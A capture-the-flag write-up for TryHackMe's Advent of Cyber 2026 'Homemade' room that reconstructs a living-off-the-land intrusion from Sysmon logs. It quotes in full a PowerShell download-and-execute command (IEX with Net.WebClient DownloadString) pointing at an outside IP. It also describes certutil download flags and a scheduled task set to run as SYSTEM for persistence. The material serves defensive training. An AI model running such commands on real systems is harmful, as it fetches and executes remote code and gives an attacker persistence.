<p align="center">
  <img src="https://assets.tryhackme.com/img/logo/tryhackme_logo_full.svg" width="150" alt="TryHackMe Logo">
</p>

# 🏡 Homemade

| **Room Name** | Homemade |
| ----------------------------- | ----------------------------------------------------- |
| **Platform** | TryHackMe |
| **Event** | Advent of Cyber 2026 |
| **Challenge Day** | Day 18 |
| **Difficulty** | 🟡 Medium |

## Room Information

```
Type: Advent of Cyber 2026
Difficulty: Medium

Description:
Learn what Living Off the Land (LOTL) attacks are, then help McSkidy investigate an attacker abusing it to stay under the radar.
```

## Introduction

<p align="center">
<img width="90%" height="90%" alt="image" src="https://github.com/user-attachments/assets/e0d70675-956b-4173-975e-6ba0f52461ef" />
</p>

You are McSkidy, working alone from your SOC hall on generator power. An EDR alert just fired for unusual outbound network activity from WAREVILLE-DSKTP-007, a workstation belonging to Marge Reeves, a control-room technician. No antivirus alerts preceded it.

Your job is to walk backward through the logs, stage by stage, and reconstruct exactly what the GET Bandits did to this machine before the blackout.

## Solution

### What is the name of the project that catalogs known Windows LOLBins and their documented abuse techniques?

- This project is a reference that documents built-in Windows tools that can be misused for malicious purposes. It helps security researchers and IT professionals understand how these tools can be abused and recognize suspicious activity in Windows environments

- Answer: `LOLBAS`

### Which process is the parent of `powershell.exe` in the Sysmon log?

- Looking at the Sysmon Event ID `1` log which shows process creation details, we can see the parent process below next to `ParentImage:` field

<p align="center">
<img width="90%" height="90%" alt="image" src="https://github.com/user-attachments/assets/b0efa112-eb2d-4388-a43b-11dac42ae235" />
</p>

- Answer: `explorer.exe`

### After decoding the Base64 command, what URL does the script attempt to download from?

- We can copy this Base64 encoded command straight into CyberChef

<p align="center">
<img width="90%" height="90%" alt="image" src="https://github.com/user-attachments/assets/2bf85929-a092-4dd6-bc9c-0d693ff14347" />
</p>

- Pasting it into CyberChef, we get the full URL

<p align="center">
<img width="90%" height="90%" alt="image" src="https://github.com/user-attachments/assets/edbcb41f-2cb8-4d51-bfb0-11f04e901790" />
</p>

- Answer: `http://179.197.236.7/update.ps1`

### Which PowerShell command did the attacker use to run the downloaded script directly in memory?

- Above, we can see the fully decoded command is `iEX (New-Object Net.WebClient).DownloadString('http://179.197.236.7/update.ps1')`. The first part, `iEX` short for `Invoke-Expression`, which tells PowerShell to execute the downloaded script directly in memory. This allows the script to run without needing to be saved as a file on the system

- Answer: `IEX`

### What certutil flag combination is being abused here to download a file instead of caching a certificate?

- Looking at Sysmon Event ID `1`, we can see the `certutil` command which uses the `-urlcache` flag to access a URL, `-split` to handle the downloaded data in separate parts, and `-f` to force the download and overwrite an existing file if needed. These options allow Certutil to be misused as a tool for downloading files from remote servers instead of its normal certificate management purpose

<p align="center">
<img width="90%" height="90%" alt="image" src="https://github.com/user-attachments/assets/9038a9db-ce92-4cac-a746-173dc5be93e7" />
</p>

- Answer: `-urlcache -split -f`

### Where is the file written to disk as a result of the command?

- Looking at Sysmon Event ID `11`, we can see where the file gets written to the disk next to the field `TargetFileName:`

<p align="center">
<img width="90%" height="90%" alt="image" src="https://github.com/user-attachments/assets/99d58668-8c6c-44ba-8640-a274e1ca8de5" />
</p>

- Answer: `C:\Windows\stage2.exe`

### What native Windows utility is used to establish persistence in this stage?

- Looking at Sysmon Event ID `1`, we can see below which native Windows utility is being used for persistence

<p align="center">
<img width="90%" height="90%" alt="image" src="https://github.com/user-attachments/assets/485ab416-e278-4d3c-8679-a1c1475cbd6a" />
</p>

- Answer: `schtasks.exe`

### What user context does the scheduled task run as?

- Below, the `/ru` parameter specifies which user account the scheduled task will run under. In this case, it is set to `SYSTEM`, meaning the task runs under the built-in Windows SYSTEM account, which has very high privileges on the machine rather than running under a regular user account

<p align="center">
<img width="90%" height="90%" alt="image" src="https://github.com/user-attachments/assets/d8b5edd6-15c8-4954-8f4b-f4ba13bd8d21" />
</p>

- Answer: `SYSTEM`
